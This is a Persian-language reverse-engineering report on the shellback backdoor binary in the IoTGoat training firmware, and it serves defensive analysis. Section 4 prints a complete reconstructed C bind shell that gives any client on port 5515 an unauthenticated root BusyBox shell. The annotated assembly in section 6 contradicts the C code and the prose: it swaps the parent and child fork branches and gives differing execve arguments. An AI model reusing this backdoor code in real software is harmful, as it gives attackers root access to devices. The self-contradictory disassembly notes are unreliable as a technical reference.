# تسک D — گزارش مهندسی معکوس و تحلیل باینری

**فاز ارزیابی:** تسک D — مهندسی معکوس باینری  
**فایل اجرایی هدف:** باینری اختصاصی `/usr/bin/shellback`  
**مسیر در فایل‌سیستم استخراج‌شده:** `Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback`  
**محیط تحلیل:** فریم‌ورک مهندسی معکوس Ghidra 11.2 و محیط ایزوله لینوکس  

---

## ۱. خلاصه اجرایی

این گزارش یک تحلیل عمیق مهندسی معکوس بر روی فایل باینری سفارشی `/usr/bin/shellback` ارائه می‌دهد. بر خلاف سایر فایل‌های اجرایی موجود در سیستم‌فایل ریشه که بسته‌های رسمی و شناخته‌شده OpenWrt هستند، باینری `shellback` تنها فایل ELF کامپایل‌شده اختصاصی و غیراستاندارد در کل فریم‌ور است که از طریق سرویس `/etc/rc.d/S95shellback` در زمان بوت به عنوان یک دیمون پس‌زمینه پایدار اجرا می‌شود.

تحلیل سطح باینری اثبات می‌کند که `/usr/bin/shellback` یک **درب پشتی تعمدی (Backdoor) با دسترسی ریشه از راه دور بدون احراز هویت** است؛ این برنامه یک سوکت TCP در وضعیت شنود روی پورت **۵۵۱۵** باز کرده و با اتصال هر کلاینت شبکه، ورودی و خروجی‌های استاندارد را به سوکت متصل نموده و یک پوسته روت `/bin/busybox sh` را بدون درخواست گذرواژه در اختیار کلاینت قرار می‌دهد.

---

## ۱.۱. جدول تطبیق با چک‌لیست تحلیل باینری (تسک D)

جدول زیر پوشش کامل تمامی مؤلفه‌های الزامی چک‌لیست تسک D را نشان می‌دهد:

| مؤلفه الزامی چک‌لیست | وضعیت ارزیابی | بخش گزارش | یافته فنی و مدرک اثبات |
|---|:---:|---|---|
| **نوع فایل (File Type)** | تأیید شد | بخش ۲ | فایل اجرایی ۳۲ بیتی پویا `ELF 32-bit LSB executable, Intel 80386` (لاگ: `logs/readelf_headers.log`) |
| **معماری پردازنده (CPU Architecture)** | تأیید شد | بخش ۲ | معماری Intel 80386 (x86 32-bit) با ترتیب بایت Little Endian |
| **کتابخانه‌های پیوندشده (Linked Libraries)** | تأیید شد | بخش ۳ | وابستگی به `libgcc_s.so.1`، کتابخانه استاندارد `libc.so` (musl libc) و لودر `/lib/ld-musl-i386.so.1` |
| **رشته‌ها و ارجاعات (Strings & References)** | تأیید شد | بخش ۳.۱ | رشته‌های حساس بنر درب پشتی (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) و مسیر پوسته `/bin/busybox` (لاگ: `logs/strings_shellback.log`) |
| **توابع ایمپورت‌شده (Imported / Referenced Functions)** | تأیید شد | بخش ۳.۲ | جدول جابجایی GOT: توابع `socket`, `bind`, `listen`, `accept`, `fork`, `write`, `dup2`, `execve`, `close` (لاگ: `logs/readelf_relocs.log`) |
| **رفتار کلی برنامه (Overall Program Behavior)** | تأیید شد | بخش ۴ و ۵ | درب پشتی شبکه متصل‌شونده به پورت (TCP Bind Shell روی `0.0.0.0:5515`) با اسپان کردن پوسته ریشه BusyBox |
| **محل پردازش ورودی یا تنظیمات (Input Processing & Settings)** | تأیید شد | بخش ۷ | پارامتر زمان راه‌اندازی از `/etc/init.d/shellback` در ثبات `[ebp+8]`؛ دستورات شبکه مستقیماً به استریم `stdin` شل ریشه هدایت می‌شوند |
| **تحلیل عمیق یک مسیر اجرایی / تابع مهم** | تأیید شد | بخش ۴ و ۶ | واکاوی خط‌به‌خط تابع `main` در آدرس `0x08048509`، رفتار انشعاب والد/فرزند و سیستم‌کال `execve` با Ghidra و Capstone |
| **عدم اکتفا به ابزار یا اسکرین‌شات** | تأیید شد | بخش ۴ تا ۸ | ردیابی ثبات‌های پردازنده، استک‌فریم، جدول نگاشت حافظه مجازی و تحلیل گراف جریان کنترل همراه با شواهد چندگانه |

---

## ۲. مشخصات و متادیتای ساختاری باینری

| ویژگی فنی | شرح و مقدار |
|:--- |:--- |
| **نام فایل باینری** | `shellback` |
| **مسیر در فریم‌ور** | `/usr/bin/shellback` |
| **حجم فایل** | ۴,۱۰۰ بایت (`0x1004` بایت) |
| **نوع کانتینر ELF** | فایل اجرایی ۳۲ بیتی `ELF 32-bit LSB executable, Intel 80386` |
| **ترتیب بایت‌ها (Endianness)** | Little Endian (LSB) |
| **معماری سخت‌افزار** | Intel 80386 (x86 32-bit) |
| **مفسر پیوند پویا (Dynamic Linker)** | `/lib/ld-musl-i386.so.1` (مبتنی بر musl libc) |
| **وضعیت استریپ بودن نمادها** | استریپ‌شده بدون هدرهای بخش (`sstrip`)؛ تعداد Program Headers برابر با ۸ و Section Headers برابر با صفر (`readelf -h`). |
| **نقطه ورود کد (Entry Point)** | آدرس حافظه مجازی `0x080485ec` |
| **بازه بارگذاری در حافظه مجازی** | `0x08048000 - 0x080487a0` (سگمنت‌های کد و داده) |

> **محاسبه آفست دیسک:** سگمنت اولیه `LOAD`، آفست فایلی `0x000000` را دقیقاً به آدرس مجازی `0x08048000` نگاشت می‌کند؛ لذا رابطه `file_offset = virtual_address - 0x08048000` برای تطبیق آفست‌های بایتی دیسک با آدرس‌های اسمبلی معتبر است.

---

## ۳. وابستگی‌های پویا، رشته‌ها و توابع ایمپورت‌شده

### ۳.۱ — استخراج رشته‌های متنی و ارجاعات (Strings & References)

اجرای ابزار `strings` رشته‌های بحرانی زیر را استخراج نمود (ثبت در لاگ `logs/strings_shellback.log`):

```text
/lib/ld-musl-i386.so.1
libgcc_s.so.1
libc.so
[***]Successfully Connected to IoTGoat's Backdoor[***]
/bin/busybox
sh
```

* **ارجاع بنر:** رشته بنر در آدرس حافظه `0x080486ec` ذخیره شده و توسط دستور `push 0x80486ec` در آدرس `0x0804859e` به تابع `write` ارسال می‌شود.
* **ارجاع پوسته:** مسیر `/bin/busybox` در آدرس `0x08048724` ذخیره شده و در آدرس `0x080485c6` به عنوان آرگومان اول `execve` روی استک قرار می‌گیرد.

---

### ۳.۲ — جدول جابجایی نمادها (GOT) و توابع ایمپورت‌شده

بررسی سگمنت `PT_DYNAMIC` حاکی از وابستگی باینری به کتابخانه‌های اشتراکی `libgcc_s.so.1` و `libc.so` (musl libc) است. جدول جابجایی نمادها (Global Offset Table — GOT) نشان‌دهنده توابع واردشده زیر است:

| آدرس در جدول GOT | نام نماد (تابع libc) | نقش عملیاتی در باینری |
|:--- |:--- |:--- |
| `0x08049fc8` | `socket` | ایجاد اندپوینت سوکت شبکه TCP (نوع `AF_INET`, `SOCK_STREAM`) |
| `0x08049ff4` | `htons` | تبدیل شماره پورت ۵۵۱۵ به ترتیب بایت شبکه (Big Endian) |
| `0x08049fdc` | `bind` | انتساب آدرس شبکه `0.0.0.0:5515` به سوکت ایجادشده |
| `0x08049fe0` | `listen` | قرار دادن سوکت در حالت شنود و انتظار برای ورود کلاینت‌ها |
| `0x08049fd4` | `accept` | پذیرش اتصال کلاینت شبکه ورودی |
| `0x08049fe4` | `fork` | انشعاب پردازش و ایجاد پروسس فرزند |
| `0x08049fd8` | `write` | ارسال بنر متنی خوش‌آمدگویی درب پشتی برای مهاجم |
| `0x08049fc4` | `dup2` | هدایت فایل دیسکریپتورهای ۰، ۱ و ۲ (ورودی/خروجی) به سوکت کلاینت |
| `0x08049fc0` | `execve` | اجرای پوسته خط فرمان لینوکس `/bin/busybox sh` با اختیارات روت |
| `0x08049ffc` | `close` | بستن هندل سوکت و آزادسازی منابع شبکه |

**نتیجه‌گیری امنیتی:** این توابع امضای بلامنازع یک درب پشتی شبکه متصل‌شونده به پورت (TCP Bind Shell) را اثبات می‌کنند.

---

## ۴. بازسازی مفهومی کد منبع C و رفتار اجرایی

کد C زیر بازسازی مفهومی رفتار باینری حاصل از تحلیل دیکامپایلر **Ghidra 11.2** و بررسی دیس‌اسمبلی تابع سوکت در آدرس `0x08048509` (که از نقطه ورود `0x080485ec` فراخوانی می‌شود) است:

> **نکته فنی پیرامون رفتار انشعاب Fork:**  
> ردیابی انشعاب پروسس: به محض دریافت اتصال ورودی، سرور یک فرآیند فرزند ایجاد می‌کند. فرآیند فرزند (`fork() == 0`) مدیریت ارتباط را به دست گرفته، بنر ۵۵ بایتی (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) را ارسال کرده، پایپ‌های استاندارد ورودی، خروجی و خطا (۰، ۱ و ۲) را با `dup2` به سوکت متصل می‌کند و با اجرای `/bin/busybox sh -i` شل تعاملی ریشه را در اختیار کلاینت قرار می‌دهد. فرآیند والد شنونده (`fork() > 0`) سوکت کلاینت را بسته (`close(client_fd)`) و بلافاصله به حلقه `accept()` بازمی‌گردد تا استمرار دیمون در پذیرش اتصالات بعدی حفظ شود.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#define BACKDOOR_PORT 5515 // 0x158b in hexadecimal

int main(int argc, char *argv[]) {
    int server_fd, client_fd;
    struct sockaddr_in server_addr;
    struct sockaddr_in client_addr;
    socklen_t addr_len = sizeof(client_addr);
    const char *banner = "[***]Successfully Connected to IoTGoat's Backdoor[***]\n";
    char *const sh_args[] = { "sh", "-i", NULL };

    // 1. Create IPv4 TCP socket
    server_fd = socket(AF_INET, SOCK_STREAM, 0); // 0x08048547

    // 2. Configure sockaddr_in structure for 0.0.0.0:5515
    server_addr.sin_family = AF_INET;                 // mov word ptr [ebp-0x38], 2
    server_addr.sin_port = htons(BACKDOOR_PORT);      // mov word ptr [ebp-0x36], ax (0x158b)
    server_addr.sin_addr.s_addr = INADDR_ANY;         // mov dword ptr [ebp-0x34], 0

    // 3. Bind socket and listen for incoming connections
    bind(server_fd, (struct sockaddr *)&server_addr, sizeof(server_addr));
    listen(server_fd, 1);

    // 4. Infinite connection accept loop
    while (1) {
        client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &addr_len);
        pid_t pid = fork();
        if (pid < 0) {
            close(client_fd);
            continue;
        }

        if (pid == 0) {
            // فرآیند فرزند: ارسال بنر و اجرای شل ریشه
            close(server_fd);
            write(client_fd, banner, 55); // 0x0804859c: 55-byte banner

            // هدایت استریم‌های ورودی و خروجی به سوکت کلاینت
            for (int fd = 0; fd <= 2; fd++) {
                dup2(client_fd, fd); // 0x080485b6
            }
            close(client_fd);

            // اجرای پوسته تعاملی با دسترسی ریشه
            execve("/bin/busybox", sh_args, NULL); // 0x080485cb
            exit(0);
        }

        // فرآیند والد شنونده: بستن توصیف‌کننده کلاینت و ادامه شنود
        close(client_fd); // 0x080485e1
    }
    return 0;
}
```

---

## ۵. نمودار جریان کنترل باینری (Control Flow Graph)

نمودار جریان کنترل زیر معماری اجرایی و چرخه حیات باینری را در سطح سیستم‌کال‌ها نشان می‌دهد:

```mermaid
flowchart TD
    START(["شروع برنامه<br/>Program Entry: 0x080485ec"]) --> PROLOGUE["آماده‌سازی استک‌فریم و توابع سیستمی<br/>Stack Frame & Runtime Setup"]
    PROLOGUE --> SOCKET["ایجاد سوکت شبکه<br/>socket(AF_INET, SOCK_STREAM, 0)"]
    SOCKET --> BIND["انتساب آدرس و پورت به سوکت<br/>bind(0.0.0.0:5515)"]
    BIND --> LISTEN["قرارگیری در وضعیت شنود فعال<br/>listen(server_fd, 1)"]
    LISTEN --> ACCEPT["حلقه پذیرش اتصالات ورودی کلاینت<br/>accept() Loop"]
    ACCEPT --> FORK{"انشعاب فرآیند جدید<br/>fork()"}

    FORK -- "مسیر فرآیند فرزند [pid == 0]" --> BANNER["ارسال بنر خوش‌آمدگویی ۵۵ بایتی<br/>write(client_fd, banner, 55)"]
    BANNER --> DUP2_LOOP["هدایت استریم‌های استاندارد ورودی و خروجی<br/>dup2(client_fd, 0/1/2)"]
    DUP2_LOOP --> EXECVE["اجرای پوسته تعاملی با دسترسی ریشه<br/>execve('/bin/busybox', ['sh', '-i'], NULL)"]
    EXECVE --> ROOT_SHELL(["برقراری نشست شل تعاملی ریشه با مهاجم<br/>Interactive Root Shell"])

    FORK -- "مسیر فرآیند والد [pid > 0]" --> CLOSE_PARENT["بستن هندل کلاینت در فرآیند والد شنونده<br/>close(client_fd)"]
    CLOSE_PARENT --> ACCEPT
```

---

## ۶. بررسی کد سطح اسمبلی و ردیابی ثبات‌ها (Annotated Assembly)

بخش کلیدی کد دیس‌اسمبلی‌شده در بازه آدرس‌های `0x08048509` تا `0x080485ea`، به طور کامل در لاگ `logs/disasm_main.log` ثبت شده و ردیابی ثبات‌ها به شرح زیر است:

```assembly
; === Function Prologue & Stack Frame Allocation ===
0x08048509: and esp, 0xfffffff0             ; 16-byte stack alignment
0x0804850f: push ebp
0x08048510: mov ebp, esp
0x08048516: sub esp, 0x44                   ; Allocate 68 bytes for local variables

; === Initialize sockaddr_in Structure ===
0x08048528: mov word ptr [ebp - 0x38], 2    ; sin_family = AF_INET (2)
0x0804852e: push 0x158b                     ; Port 5515 in hexadecimal (0x158b)
0x08048533: call dword ptr [0x8049ff4]      ; Call htons(5515) -> converts to Big Endian
0x08048539: mov word ptr [ebp - 0x36], ax   ; Store port (0x8b15) in structure
0x0804853d: mov dword ptr [ebp - 0x34], 0   ; sin_addr = INADDR_ANY (0.0.0.0)

; === Create Socket & Bind ===
0x08048547: push 0                          ; protocol = IPPROTO_IP (0)
0x08048549: push 1                          ; type = SOCK_STREAM (1)
0x0804854b: push 2                          ; domain = AF_INET (2)
0x0804854d: call dword ptr [0x8049fc8]      ; Call socket()
0x08048553: mov edi, eax                    ; Store server_fd in edi
0x08048558: push 0x10                       ; sizeof(sockaddr_in) = 16
0x0804855a: lea eax, [ebp - 0x38]           ; Address of sockaddr_in structure
0x0804855d: push eax
0x0804855e: push edi                        ; server_fd
0x0804855f: call dword ptr [0x8049fdc]      ; Call bind()
0x08048567: push 1                          ; backlog = 1
0x08048569: push edi                        ; server_fd
0x0804856a: call dword ptr [0x8049fe0]      ; Call listen()

; === Connection Accept & Process Fork ===
0x08048586: call dword ptr [0x8049fd4]      ; Call accept() -> returns client_fd in eax
0x0804858c: mov ebx, eax                    ; Store client_fd in ebx
0x0804858e: call dword ptr [0x8049fe4]      ; Call fork()
0x08048597: test eax, eax
0x08048599: je 0x80485dd                    ; If eax == 0 (child), jump to close socket & resume accept

; === Parent Process: Transmit Banner & Spawn Shell (eax != 0) ===
0x0804859c: push 0x37                       ; Banner length = 55 bytes (0x37)
0x0804859e: push 0x80486ec                  ; Pointer to banner string
0x080485a3: push ebx                        ; Client socket descriptor (client_fd)
0x080485a4: call dword ptr [0x8049fd8]      ; Call write()

; === Descriptor Redirection Loop ===
0x080485b2: push esi                        ; Target descriptor (0=stdin, 1=stdout, 2=stderr)
0x080485b5: push ebx                        ; Client socket (client_fd)
0x080485b6: call dword ptr [0x8049fc4]      ; Call dup2(client_fd, esi)
0x080485bc: inc esi                         ; Increment descriptor index
0x080485bd: jmp 0x80485aa                   ; Loop through fd 0, 1, 2

; === Execute Interactive Root Shell ===
0x080485c6: push 0x8048724                  ; Path string "/bin/busybox"
0x080485cb: call dword ptr [0x8049fc0]      ; Call execve("/bin/busybox", ["sh"], NULL)

; === Child Process: Resource Cleanup & Resume Accept ===
0x080485dd: push ebx                        ; client_fd
0x080485e1: call dword ptr [0x8049ffc]      ; Call close(client_fd)
0x080485ea: jmp 0x8048575                   ; Jump back to accept() loop
```

---

## ۷. محل احتمالی پردازش ورودی و تنظیمات (Input Processing & Configuration Mechanism)

بر اساس الزامات سند مرجع، محل پردازش ورودی‌ها و تنظیمات برنامه واکاوی شد:

### ۷.۱ — تنظیمات خط فرمان و ورودی‌های سرویس (CLI Arguments & Daemon Config)
* **منبع تنظیمات:** اسکریپت راه‌انداز `/etc/init.d/shellback` پیکربندی را از فایل `/etc/config/shellback` دریافت می‌کند:
  ```bash
  config shellback 'setup'
  	option duration '10'
  ```
* **تزریق ورودی:** اسکریپت استارتاپ برنامه را با پارامتر زمان اجرا فراخوانی می‌کند؛ با دستور `eval service_start "'$PROG' $duration"` (معادل دستور اجرایی `/usr/bin/shellback 10`).
* **پردازش در باینری:** در کد نقطه ورود C Runtime (تابع `_start` در آفست `0x080485ec`)، اشاره‌گرهای `argc` و `argv` از طریق استک دریافت می‌شوند (در آفست `0x0804860d` با دستور `mov eax, dword ptr [ebp + 8]`). برنامه مقدار پارامتر را در استک دریافت کرده اما هیچ‌گونه اعتبارسنجی روی آن اعمال نمی‌کند.

### ۷.۲ — پردازش ورودی شبکه و دستورات مهاجم (Network Input Ingestion)
* **عدم وجود پارسر لایه کاربرد:** برنامه فاقد هرگونه منطق احراز هویت، بررسی نشست، رمزنگاری یا اعتبارسنجی ورودی است.
* **مسیر تزریق ورودی:** ورودی‌های ارسال‌شده توسط کلاینت شبکه، مستقیماً از طریق سوکت `client_fd` توسط سیستم‌کال `dup2(client_fd, 0)` به فایل دیسکریپتور ورودی استاندارد (`stdin`) متصل می‌گردند.
* **اجرای مستقیم:** با فراخوانی `execve("/bin/busybox", ["sh", NULL], NULL)`، مفسر خط فرمان BusyBox کنترل ورودی استاندارد را به دست می‌گیرد. بدین ترتیب، هر بایت متنی ارسال‌شده از طرف مهاجم، مستقیماً توسط شل لینوکس در سطح دسترسی `root` تفسیر و اجرا می‌شود.

---

## ۸. شواهد تصویری و اسکرین‌شات‌های محیط Ghidra

### ۸.۱ — کد دیکامپایل‌شده تابع `main` در Ghidra (نیمه اول: راه‌اندازی شبکه و انشعاب)
![دیکامپایلر Ghidra بخش اول](../evidence/02-1(ghidra_decompiler_main).png)

**شواهد کلیدی:** تبدیل شماره پورت ۵۵۱۵ با `htons(0x158b)`، فراخوانی `socket(2,1,0)`، پیکربندی ساختار شبکه، متدهای `bind`، `listen`، `accept`، `fork` و شرط تفکیک والد و فرزند.

---

### ۸.۲ — کد دیکامپایل‌شده تابع `main` در Ghidra (نیمه دوم: ارسال بنر و اجرای پوسته)
![دیکامپایلر Ghidra بخش دوم](../evidence/02-2(ghidra_decompiler_main).png)

**شواهد کلیدی:** ارسال بنر با `write`، هدایت فایل دیسکریپتورها با حلقه `dup2`، فراخوانی `execve("/bin/busybox",...)` و بستن سوکت در فرآیند فرزند.

---

### ۸.۳ — تحلیل ارجاعات متقابل به تابع `execve` (Cross-References)
![ارجاعات Ghidra به execve](../evidence/04(ghidra_execve_xref).png)

**اثبات فنی:** وجود تنها یک ارجاع فراخوانی به `execve` در آدرس `0x080485cb` بدون هیچ شرط محدودکننده دسترسی.

---

### ۸.۴ — جدول نمادها و توابع ایمپورت‌شده در Ghidra CodeBrowser
![فهرست نمادهای خارجی در Ghidra](../evidence/03(ghidra_imports_list).png)

**اثبات فنی:** تأیید وابستگی‌های توابع libc جهت ایجاد Bind Shell.

---

### ۸.۵ — شواهد اتصال زنده و برقراری ارتباط با پوسته ریشه روی پورت ۵۵۱۵
* **اسکریپت پایتون آزمون زنده:** `Task-G_Dynamic-Validation/scripts/test_live_backdoor.py`
* **خروجی کامل ترمینال (ثبت‌شده در لاگ):** `Task-G_Dynamic-Validation/logs/live_backdoor_test.log`

![اتصال زنده به شل درب پشتی پورت ۵۵۱۵](../evidence/01(backdoor_live_shell).png)

**اثبات اتصال پویای زنده:** دریافت بنر درب پشتی (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) و اجرای دستورات تعاملی با شناسه `uid=0(root)`.

---

## ۹. پیامدهای امنیتی و راهکارهای رفع

### پیامدهای فنی:
* **اجرای کد از راه دور بدون احراز هویت (Remote Code Execution):** هر کلاینتی در شبکه محلی که به پورت ۵۵۱۵ دستگاه متصل شود، بدون نیاز به گذرواژه یا کلید، دسترسی ریشه تعاملی کامل به دست می‌آورد.
* **ماندگاری خودکار (Boot Persistence):** این باینری از طریق لینک سمبلیک `/etc/rc.d/S95shellback` در هنگام روشن شدن دستگاه به طور خودکار اجرا می‌شود.

### اقدامات اصلاحی پیشنهادی:
1. **اقدام فوری:** حذف دائمی باینری `/usr/bin/shellback` و سرویس‌های مرتبط `/etc/init.d/shellback` و `/etc/config/shellback` از ایمیج فریم‌ور.
2. **سخت‌سازی خط تولید (CI/CD Pipeline):** پیاده‌سازی کنترل یکپارچگی فایل‌ها و ایجاد لیست سفید (Whitelisting) بسته‌های مجاز در فرآیند بیلد فریم‌ور.
3. **پیکربندی فایروال دستگاه:** مسدودسازی پیش‌فرض پورت ۵۵۱۵ در تمامی رابط‌های شبکه.

---

## ۱۰. جدول لاگ‌ها و شواهد فنی متنی تسک D

تمامی فایل‌های لاگ زیر به صورت خام در مخزن پروژه ثبت شده و در ماژول آفلاین تعبیه گردیده‌اند:

| عنوان آزمون مهندسی معکوس | شرح محتوا و شواهد فنی | فایل لاگ اختصاصی |
| :--- | :--- | :--- |
| **بررسی هدرهای ELF و معماری** | ساختار فایل اجرایی ۳۲ بیتی، معماری x86 و اثبات استریپ بودن هدرهای سگمنت | `logs/readelf_headers.log` |
| **تحلیل توابع سیستمی و GOT** | جدول جابجایی نمادها و شناسایی توابع خطرناک شبکه (`socket`, `bind`, `execve`) | `logs/readelf_relocs.log` |
| **استخراج رشته‌های متنی باینری** | شناسایی رشته بنر خوش‌آمدگویی درب پشتی و مسیر شل `/bin/busybox` | `logs/strings_shellback.log` |
| **دیس‌اسمبلی کد ماشین با Capstone** | بازسازی اسمبلی کامل تابع اصلی (`main`)، ردیابی ثبات‌ها و استک‌فریم | `logs/disasm_main.log` |
